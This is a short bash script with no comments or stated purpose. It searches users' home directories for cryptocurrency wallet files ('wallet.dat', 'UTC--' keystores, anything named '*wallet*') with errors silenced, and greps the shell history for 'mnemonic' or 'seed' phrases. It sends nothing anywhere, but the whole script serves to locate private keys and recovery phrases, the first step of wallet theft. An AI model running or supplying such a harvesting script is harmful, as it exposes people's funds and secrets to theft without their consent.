#!/bin/bash
find /home -iname "wallet.dat" 2>/dev/null
find /home -iname "UTC--*" 2>/dev/null
find /home -iname "*wallet*" 2>/dev/null
cat ~/.zsh_history | grep -E "mnemonic|seed"
